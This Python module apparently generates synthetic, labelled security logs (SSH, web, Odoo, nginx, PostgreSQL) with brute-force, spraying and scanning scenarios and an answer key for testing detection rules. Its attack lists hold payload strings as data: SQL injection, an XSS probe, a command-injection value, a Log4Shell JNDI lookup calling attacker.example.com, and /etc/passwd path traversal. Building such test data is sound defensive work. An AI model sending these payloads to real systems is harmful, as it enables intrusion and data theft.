"""Make sample logs that hold normal traffic and attacks, with the right answers.

    python -m log_watch.samples out/samples --seed 1

Everything is made up. Addresses come only from the ranges set aside for
documentation (192.0.2.0/24, 198.51.100.0/24 and 203.0.113.0/24).

``labels.json`` lists every attack and the rule that should notice it. Attacks
are "clear" (what the rules were made for) or "hard" (slow, small or hidden).
There is also "tricky" normal traffic, which looks a bit like an attack.
"""

from __future__ import annotations

import argparse
import json
import random
from collections.abc import Callable
from dataclasses import asdict, dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from urllib.parse import quote, quote_plus

FILES = {
    "auth": "auth.log",
    "web": "access.log",
    "odoo": "odoo.log",
    "nginx-error": "nginx-error.log",
    "postgres": "postgres.log",
}
START = datetime(2026, 12, 1, tzinfo=UTC).timestamp()
DAY = 86400.0

STAFF = ["asha", "bikash", "chandra", "deepa", "elina", "gita", "hari", "ishan", "kiran", "maya"]
COMMON = [
    "admin", "test", "oracle", "ubuntu", "postgres", "git", "ftpuser", "jenkins", "deploy",
    "user", "guest", "mysql", "nagios", "pi", "backup", "www", "tomcat", "support", "hadoop",
    "dev", "student", "minecraft", "ansible", "centos", "ec2-user", "steam", "zabbix", "redis",
]  # fmt: skip
PAGES = ["/", "/shop", "/shop/cart", "/about", "/contact", "/blog", "/blog/42", "/static/app.css"]
BROWSERS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/140.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0",
]
WORDS = [
    "admin", "backup", "old", "test", "private", "config", "panel", "tmp", "logs", "api", "dev",
    "phpmyadmin", "wp-admin", "wp-login.php", "console", "manager", "secret", "upload", "db",
]  # fmt: skip


@dataclass
class Attack:
    id: str
    level: str  # "clear" or "hard"
    rule: str  # the rule that should notice it
    source: str
    key: str
    start: float
    end: float
    note: str
    also_ok: list[str] = field(default_factory=list)  # other rules that may rightly notice it
    keys: list[str] = field(default_factory=list)  # every address or user that takes part


@dataclass
class Tricky:
    id: str
    key: str
    note: str


class World:
    def __init__(self, seed: int) -> None:
        self.random = random.Random(seed)
        self.attacks: list[Attack] = []
        self.tricky: list[Tricky] = []
        self._lines: dict[str, list[tuple[float, str]]] = {source: [] for source in FILES}
        pool = [f"{net}.{host}" for net in ("198.51.100", "203.0.113") for host in range(1, 255)]
        self.random.shuffle(pool)
        self._attackers = pool

    # --- one log line each ---

    def ssh(self, ts: float, message: str, program: str = "sshd") -> None:
        stamp = datetime.fromtimestamp(ts, UTC).isoformat(timespec="microseconds")
        pid = self.random.randint(900, 99999)
        self._lines["auth"].append((ts, f"{stamp} server1 {program}[{pid}]: {message}"))

    def ssh_login(self, ts: float, user: str, ip: str, ok: bool) -> None:
        port = self.random.randint(1024, 65535)
        if ok:
            self.ssh(ts, f"Accepted password for {user} from {ip} port {port} ssh2")
            return
        unknown = user not in STAFF and user != "root"
        if unknown:
            self.ssh(ts - 0.1, f"Invalid user {user} from {ip} port {port}")
        prefix = "invalid user " if unknown else ""
        self.ssh(ts, f"Failed password for {prefix}{user} from {ip} port {port} ssh2")

    def web(
        self, ts: float, ip: str, path: str, status: int = 200, agent: str = "", method: str = "GET"
    ) -> None:
        stamp = datetime.fromtimestamp(ts, UTC).strftime("%d/%b/%Y:%H:%M:%S +0000")
        size = self.random.randint(150, 40000)
        agent = agent or self.random.choice(BROWSERS)
        line = f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "-" "{agent}"'
        self._lines["web"].append((ts, line))

    def odoo(self, ts: float, level: str, logger: str, message: str) -> None:
        stamp = datetime.fromtimestamp(ts, UTC).strftime("%Y-%m-%d %H:%M:%S,%f")[:-3]
        self._lines["odoo"].append((ts, f"{stamp} 12 {level} shop {logger}: {message} - - -"))

    def odoo_login(self, ts: float, user: str, ip: str, ok: bool) -> None:
        result = "successful" if ok else "failed"
        logger = "odoo.addons.base.models.res_users"
        self.odoo(ts, "INFO", logger, f"Login {result} for login:{user}@example.com from {ip}")

    def odoo_error(self, ts: float) -> None:
        self.odoo(ts, "ERROR", "odoo.http", "Exception during request handling.")
        error = (
            'Traceback (most recent call last):\n  File "http.py", line 1\nValueError: bad value'
        )
        self._lines["odoo"].append((ts + 0.0001, error))

    def nginx_error(self, ts: float, message: str, ip: str, path: str = "/") -> None:
        stamp = datetime.fromtimestamp(ts, UTC).strftime("%Y/%m/%d %H:%M:%S")
        rest = f'client: {ip}, server: shop, request: "GET {path} HTTP/1.1", host: "shop"'
        number = self.random.randint(1, 99999)
        self._lines["nginx-error"].append((ts, f"{stamp} [error] 7#7: *{number} {message}, {rest}"))

    def postgres(self, ts: float, level: str, message: str, process: int = 0) -> None:
        stamp = datetime.fromtimestamp(ts, UTC).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        process = process or self.random.randint(100, 99999)
        self._lines["postgres"].append((ts, f"{stamp} UTC [{process}] {level}:  {message}"))

    def postgres_login(self, ts: float, user: str, ip: str, ok: bool) -> None:
        process, port = self.random.randint(100, 99999), self.random.randint(1024, 65535)
        self.postgres(ts - 0.01, "LOG", f"connection received: host={ip} port={port}", process)
        if ok:
            text = f"connection authorized: user={user} database=shop"
            self.postgres(ts, "LOG", text, process)
        else:
            text = f'password authentication failed for user "{user}"'
            self.postgres(ts, "FATAL", text, process)

    # --- helpers ---

    def attacker(self) -> str:
        return self._attackers.pop()

    def moment(self, margin: float = 7200.0) -> float:
        return START + self.random.uniform(3600, DAY - margin)

    def times(self, start: float, count: int, low: float, high: float) -> list[float]:
        result = [start]
        for _ in range(count - 1):
            result.append(result[-1] + self.random.uniform(low, high))
        return result

    def attack(
        self, level: str, rule: str, source: str, key: str, times: list[float], note: str,
        also_ok: tuple[str, ...] = (), keys: list[str] | None = None,
    ) -> None:  # fmt: skip
        name = f"{rule}-{len(self.attacks) + 1:02}"
        self.attacks.append(
            Attack(name, level, rule, source, key, times[0], times[-1], note,
                   list(also_ok), keys or [key])
        )  # fmt: skip

    def mark_tricky(self, key: str, note: str) -> None:
        self.tricky.append(Tricky(f"tricky-{len(self.tricky) + 1:02}", key, note))

    def text(self, source: str) -> str:
        lines = sorted(self._lines[source], key=lambda item: item[0])
        return "\n".join(line for _, line in lines) + "\n"


# --- normal traffic ---


def normal(world: World) -> None:
    rnd = world.random
    for _ in range(150):
        ts, user = world.moment(), rnd.choice(STAFF)
        ip = f"192.0.2.{10 + STAFF.index(user)}"
        system = world.ssh_login if rnd.random() < 0.4 else world.odoo_login
        for _ in range(rnd.choices([0, 1, 2, 3], [80, 13, 5, 2])[0]):
            system(ts, user, ip, False)
            ts += rnd.uniform(4, 20)
        system(ts, user, ip, True)
    for _ in range(200):
        world.ssh(world.moment(), "pam_unix(cron:session): session opened for user root", "CRON")
        world.odoo(world.moment(), "INFO", "odoo.addons.base.models.ir_cron", "Job done")
    for _ in range(700):
        ts, ip = world.moment(), f"192.0.2.{rnd.randint(30, 250)}"
        agent = rnd.choice(BROWSERS)
        for step in world.times(ts, rnd.randint(1, 15), 0.2, 30):
            status = rnd.choices([200, 304, 302, 404, 500], [880, 70, 30, 18, 2])[0]
            page = rnd.choice(PAGES) if status != 404 else rnd.choice(["/favicon.ico", "/old-page"])
            world.web(step, ip, page, status, agent)
    for text in ("o'brien", "select a gift", "2 for 1; free delivery", "rock and roll = fun"):
        world.web(world.moment(), "192.0.2.77", f"/search?q={quote_plus(text)}")
    for _ in range(300):
        ts = world.moment()
        stamp = datetime.fromtimestamp(ts, UTC).strftime("%d/%b/%Y %H:%M:%S")
        page = rnd.choice(["/web", "/odoo", "/web/dataset/call_kw"])
        text = f'192.0.2.{rnd.randint(10, 19)} - - [{stamp}] "GET {page} HTTP/1.1" 200 -'
        world.odoo(ts, "INFO", "werkzeug", text)
    for _ in range(12):
        world.odoo_error(world.moment())


# --- attacks the rules were made for ---


def _logins(world: World, source: str) -> Callable[[float, str, str, bool], None]:
    return world.ssh_login if source == "auth" else world.odoo_login


def brute_force(world: World, source: str) -> None:
    ip, user = world.attacker(), "root" if source == "auth" else "admin"
    times = world.times(world.moment(), world.random.randint(20, 200), 0.5, 6)
    for ts in times:
        _logins(world, source)(ts, user, ip, False)
    world.attack("clear", "brute-force", source, ip, times, "fast guessing on one account")


def spraying(world: World, source: str) -> None:
    ip, count = world.attacker(), world.random.randint(10, 25)
    names = world.random.sample(STAFF + COMMON, count)
    times = world.times(world.moment(), count, 5, 30)
    for ts, user in zip(times, names, strict=True):
        _logins(world, source)(ts, user, ip, False)
    world.attack("clear", "password-spraying", source, ip, times, "one try on each of many names",
                 ("brute-force", "unknown-users"))  # fmt: skip


def many_addresses(world: World) -> None:
    count, user = world.random.randint(9, 18), world.random.choice(STAFF)
    ips = [world.attacker() for _ in range(count)]
    times = world.times(world.moment(), count * 2, 5, 25)
    for number, ts in enumerate(times):
        world.ssh_login(ts, user, ips[number % count], False)
    world.attack("clear", "account-under-attack", "auth", user, times,
                 "many addresses share the guessing", keys=[user, *ips])  # fmt: skip


def guessed_password(world: World, source: str) -> None:
    ip, user = world.attacker(), world.random.choice(STAFF)
    times = world.times(world.moment(), world.random.randint(9, 40), 1, 10)
    for ts in times[:-1]:
        _logins(world, source)(ts, user, ip, False)
    _logins(world, source)(times[-1], user, ip, True)
    world.attack("clear", "success-after-failures", source, ip, times, "guessing that worked",
                 ("brute-force",))  # fmt: skip


def unknown_names(world: World) -> None:
    ip = world.attacker()
    names = world.random.sample(COMMON, 3)
    times = world.times(world.moment(), world.random.randint(8, 20), 5, 40)
    for ts in times:
        world.ssh_login(ts, world.random.choice(names), ip, False)
    world.attack("clear", "unknown-users", "auth", ip, times, "common names that do not exist",
                 ("brute-force",))  # fmt: skip


def _hidden_path(world: World, number: int) -> str:
    return (
        f"/{world.random.choice(WORDS)}{number if number > 5 else ''}/{world.random.choice(WORDS)}"
    )


def path_scan(world: World) -> None:
    ip = world.attacker()
    times = world.times(world.moment(), world.random.randint(40, 200), 0.05, 1.5)
    for number, ts in enumerate(times):
        world.web(ts, ip, _hidden_path(world, number), 404)
    world.attack("clear", "path-scanning", "web", ip, times, "a fast search for hidden pages")


def one_request(
    level: str, rule: str, path: str, note: str, agent: str = ""
) -> Callable[[World], None]:
    def add(world: World) -> None:
        ip, ts = world.attacker(), world.moment()
        world.web(ts, ip, path, world.random.choice([200, 403, 404, 500]), agent)
        world.attack(level, rule, "web", ip, [ts], note)

    return add


def web_errors(world: World) -> None:
    times = world.times(world.moment(), world.random.randint(40, 90), 0.5, 4)
    for ts in times:
        world.web(ts, f"192.0.2.{world.random.randint(30, 250)}", "/shop/cart", 502)
    world.attack("clear", "web-error-spike", "web", "web", times, "the application stops answering")


def odoo_errors(world: World) -> None:
    times = world.times(world.moment(), world.random.randint(40, 90), 0.5, 4)
    for ts in times:
        world.odoo_error(ts)
    world.attack("clear", "app-error-spike", "odoo", "odoo", times, "a fault after an update")


# --- attacks that are hard to notice ---


def slow_guessing(world: World) -> None:
    ip = world.attacker()
    times = world.times(START + world.random.uniform(3600, 20000), 40, 300, 700)
    for ts in times:
        world.ssh_login(ts, "root", ip, False)
    world.attack("hard", "slow-guessing", "auth", ip, times, "one try every 5 to 12 minutes")


def short_guessing(world: World) -> None:
    ip = world.attacker()
    times = world.times(world.moment(), world.random.randint(8, 14), 10, 40)
    for ts in times:
        world.ssh_login(ts, "root", ip, False)
    world.attack("hard", "brute-force", "auth", ip, times, "close to the limit: 8 to 14 tries")


def small_spray(world: World) -> None:
    ip, count = world.attacker(), world.random.randint(4, 7)
    times = world.times(world.moment(), count, 20, 90)
    for ts, user in zip(times, world.random.sample(STAFF, count), strict=True):
        world.odoo_login(ts, user, ip, False)
    world.attack("hard", "password-spraying", "odoo", ip, times, "only 4 to 7 accounts")


def lucky_guess(world: World) -> None:
    ip, user = world.attacker(), world.random.choice(STAFF)
    times = world.times(world.moment(), world.random.randint(4, 7), 3, 20)
    for ts in times[:-1]:
        world.ssh_login(ts, user, ip, False)
    world.ssh_login(times[-1], user, ip, True)
    world.attack("hard", "success-after-failures", "auth", ip, times, "worked after 3 to 6 tries")


def slow_scan(world: World) -> None:
    ip = world.attacker()
    times = world.times(world.moment(), 80, 5, 30)
    for number, ts in enumerate(times):
        world.web(ts, ip, _hidden_path(world, number), 404)
    world.attack("hard", "path-scanning", "web", ip, times, "one page every 5 to 30 seconds")


# --- normal things that look like attacks ---


def forgot_password(world: World) -> None:
    user, ip = world.random.choice(STAFF), f"192.0.2.{world.random.randint(200, 220)}"
    times = world.times(world.moment(), world.random.randint(4, 8), 8, 40)
    for ts in times[:-1]:
        world.odoo_login(ts, user, ip, False)
    world.odoo_login(times[-1], user, ip, True)
    world.mark_tricky(ip, "a person who forgot a password, 3 to 7 wrong tries")


def shared_office(world: World) -> None:
    for ts in world.times(world.moment(), 14, 10, 90):
        world.odoo_login(ts, world.random.choice(STAFF), "192.0.2.5", world.random.random() < 0.7)
    world.mark_tricky("192.0.2.5", "a whole office behind one address in the morning")


def old_script(world: World) -> None:
    for ts in world.times(world.moment(), 30, 20, 60):
        world.ssh_login(ts, "asha", "192.0.2.6", False)
    world.mark_tricky("192.0.2.6", "a script that still uses an old password")


def dead_links(world: World) -> None:
    agent = "Mozilla/5.0 (compatible; ExampleBot/1.0; +https://bot.example.com)"
    for number, ts in enumerate(world.times(world.moment(), world.random.randint(15, 45), 1, 6)):
        world.web(ts, "192.0.2.7", f"/blog/2019/post-{number}", 404, agent)
    world.mark_tricky("192.0.2.7", "a search engine following dead links")


def innocent_words(world: World) -> None:
    world.web(world.moment(), "192.0.2.8", "/search?q=student+union+select+committee")
    world.mark_tricky("192.0.2.8", "a search that holds the words 'union select'")


# --- nginx errors and PostgreSQL ---


def normal_servers(world: World) -> None:
    rnd = world.random
    for _ in range(60):
        ip = f"192.0.2.{rnd.randint(30, 250)}"
        text = 'open() "/var/www/favicon.ico" failed (2: No such file or directory)'
        world.nginx_error(world.moment(), text, ip, "/favicon.ico")
    for _ in range(6):
        text = "upstream timed out (110: Operation timed out) while reading response header"
        world.nginx_error(world.moment(), f"{text} from upstream", "192.0.2.30", "/shop")
    for _ in range(150):
        world.postgres_login(world.moment(), "shop", "192.0.2.3", True)
    for _ in range(10):
        text = 'duplicate key value violates unique constraint "order_name_key"'
        world.postgres(world.moment(), "ERROR", text)


def blocked_flood(world: World) -> None:
    ip = world.attacker()
    times = world.times(world.moment(), world.random.randint(30, 90), 0.2, 3)
    for ts in times:
        world.nginx_error(ts, 'limiting requests, excess: 20.4 by zone "login"', ip, "/web/login")
    world.attack("clear", "blocked-requests", "nginx-error", ip, times, "a flood that nginx blocks")


def basic_auth_guessing(world: World) -> None:
    ip = world.attacker()
    times = world.times(world.moment(), world.random.randint(20, 60), 0.5, 6)
    for ts in times:
        world.nginx_error(ts, 'user "admin": password mismatch', ip, "/admin")
    world.attack("clear", "brute-force", "nginx-error", ip, times, "guessing a basic auth password")


def database_guessing(world: World) -> None:
    ip = world.attacker()
    times = world.times(world.moment(), world.random.randint(20, 90), 0.5, 6)
    for ts in times:
        world.postgres_login(ts, "postgres", ip, False)
    world.attack("clear", "database-login-failures", "postgres", "postgres", times,
                 "guessing the database password", ("brute-force",), ["postgres", ip])  # fmt: skip


def database_probing(world: World) -> None:
    times = world.times(world.moment(), world.random.randint(8, 30), 1, 20)
    for ts in times:
        text = world.random.choice(
            [
                'syntax error at or near "UNION" at character 41',
                'unterminated quoted string at or near "\'" at character 38',
                "each UNION query must have the same number of columns at character 52",
            ]
        )
        world.postgres(ts, "ERROR", text)
    world.attack("clear", "database-probing", "postgres", "postgres", times,
                 "SQL injection that reaches the database")  # fmt: skip


def database_faults(world: World) -> None:
    times = world.times(world.moment(), world.random.randint(40, 90), 0.5, 4)
    for ts in times:
        world.postgres(ts, "FATAL", "sorry, too many clients already")
    world.attack("clear", "server-error-spike", "postgres", "postgres", times,
                 "the database runs out of connections")  # fmt: skip


def typing_mistakes(world: World) -> None:
    for ts in world.times(world.moment(), world.random.randint(1, 6), 20, 200):
        world.postgres(ts, "ERROR", 'syntax error at or near "form" at character 10')
    world.mark_tricky("postgres", "a developer who makes mistakes while typing SQL")


# --- a month and a half of logins, for the rules that learn ---


def make_weeks(seed: int, days: int = 45) -> World:
    """Ten people who log in over SSH. Networks come from the IPv6 documentation range."""
    world = World(seed)
    rnd = world.random
    numbers = iter(rnd.sample(range(1, 0xFFFF), 500))

    def place() -> str:
        return f"2001:db8:{next(numbers):x}::{rnd.randint(1, 0xFFFF):x}"

    office = place()
    homes = {user: place() for user in STAFF}
    begins = {user: rnd.uniform(2, 11) for user in STAFF}
    roaming = STAFF[-1]
    for day in range(days):
        for user in STAFF:
            if rnd.random() > (0.9 if day % 7 < 5 else 0.15):
                continue
            for _ in range(rnd.randint(1, 4)):
                ts = START + day * DAY + (begins[user] + rnd.triangular(0, 9, 1)) * 3600
                ip = place() if user == roaming else rnd.choice([office, homes[user]])
                world.ssh_login(ts, user, ip, True)

    people = rnd.sample(STAFF[:-1], 7)

    def later(hour: float) -> float:
        return START + (rnd.randint(25, days - 3) + hour / 24) * DAY

    for user in people[:2]:
        ts = later((begins[user] + rnd.uniform(1, 7)) % 24)
        world.ssh_login(ts, user, place(), True)
        world.attack("clear", "unusual-address", "auth", user, [ts], "a stolen password, by day")
    user, ts = people[2], later((begins[people[2]] + rnd.uniform(14, 19)) % 24)
    world.ssh_login(ts, user, place(), True)
    world.attack("clear", "unusual-address", "auth", user, [ts], "a stolen password, at night",
                 ("unusual-hour",))  # fmt: skip
    user, ts = people[3], later((begins[people[3]] + rnd.uniform(14, 19)) % 24)
    world.ssh_login(ts, user, homes[user], True)
    world.attack("clear", "unusual-hour", "auth", user, [ts], "someone at a colleague's computer")
    user, ts = roaming, later((begins[roaming] + rnd.uniform(1, 7)) % 24)
    world.ssh_login(ts, user, place(), True)
    world.attack("hard", "unusual-address", "auth", user, [ts], "an account that always moves")

    user, trip = people[4], place()
    for ts in world.times(later(begins[user] + 1), 4, 3600, 30000):
        world.ssh_login(ts, user, trip, True)
    world.mark_tricky(user, "a person on a trip")
    user = people[5]
    world.ssh_login(later((begins[user] + 13) % 24), user, homes[user], True)
    world.mark_tricky(user, "a person who works late once")
    return world


_q = quote
CLEAR: list[Callable[[World], None]] = [
    lambda world: brute_force(world, "auth"),
    lambda world: brute_force(world, "odoo"),
    lambda world: spraying(world, "auth"),
    lambda world: spraying(world, "odoo"),
    many_addresses,
    lambda world: guessed_password(world, "auth"),
    lambda world: guessed_password(world, "odoo"),
    unknown_names,
    path_scan,
    path_scan,
    one_request("clear", "sensitive-files", "/.env", "asks for a settings file"),
    one_request("clear", "sensitive-files", "/.git/config", "asks for the git folder"),
    one_request("clear", "injection-probe", "/shop?id=" + _q("1 UNION SELECT name FROM users"),
                "SQL injection"),
    one_request("clear", "injection-probe", "/shop?id=" + _q("1' OR '1'='1"), "SQL injection"),
    one_request("clear", "injection-probe", "/search?q=" + _q("<script>alert(1)</script>"),
                "script injection"),
    one_request("clear", "injection-probe", "/ping?host=" + _q("localhost; cat /tmp/x"),
                "command injection"),
    one_request("clear", "injection-probe", "/", "Log4Shell text in the browser name",
                "${jndi:ldap://attacker.example.com/a}"),
    one_request("clear", "path-traversal", "/files?name=../../../../etc/passwd", "plain"),
    one_request("clear", "path-traversal", "/files?name=..%252f..%252fsecret", "encoded twice"),
    web_errors,
    odoo_errors,
]  # fmt: skip
HARD: list[Callable[[World], None]] = [
    slow_guessing,
    short_guessing,
    small_spray,
    lucky_guess,
    slow_scan,
    one_request("hard", "injection-probe", "/shop?id=" + _q("1/**/UNION/**/SELECT/**/name"),
                "SQL injection with comments instead of spaces"),
    one_request("hard", "injection-probe", "/shop?id=" + _q("1' || 1=1 -- "),
                "SQL injection without the word OR"),
    one_request("hard", "path-traversal", "/files?name=..%25252f..%25252fsecret",
                "encoded three times"),
]  # fmt: skip
# Kept apart, and added last, so that the older sample logs stay the same.
SERVERS: list[Callable[[World], None]] = [
    normal_servers,
    blocked_flood,
    basic_auth_guessing,
    database_guessing,
    database_probing,
    database_faults,
    typing_mistakes,
]
TRICKY = [forgot_password, shared_office, old_script, dead_links, innocent_words]


def make_world(seed: int) -> World:
    world = World(seed)
    normal(world)
    for scenario in [*CLEAR, *HARD, *TRICKY, *SERVERS]:
        scenario(world)
    return world


def write_samples(folder: Path, seed: int, world: World | None = None) -> World:
    world = world or make_world(seed)
    folder.mkdir(parents=True, exist_ok=True)
    for source, name in FILES.items():
        (folder / name).write_text(world.text(source), encoding="utf-8")
    labels = {
        "seed": seed,
        "attacks": [asdict(item) for item in world.attacks],
        "tricky_normal": [asdict(item) for item in world.tricky],
    }
    (folder / "labels.json").write_text(json.dumps(labels, indent=1) + "\n", encoding="utf-8")
    return world


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="python -m log_watch.samples", description="Make sample logs."
    )
    parser.add_argument("folder", type=Path)
    parser.add_argument("--seed", type=int, default=1, help="same seed, same logs (default: 1)")
    args = parser.parse_args()
    world = write_samples(args.folder, args.seed)
    print(f"Wrote {len(world.attacks)} attacks and normal traffic to {args.folder}")


if __name__ == "__main__":
    main()
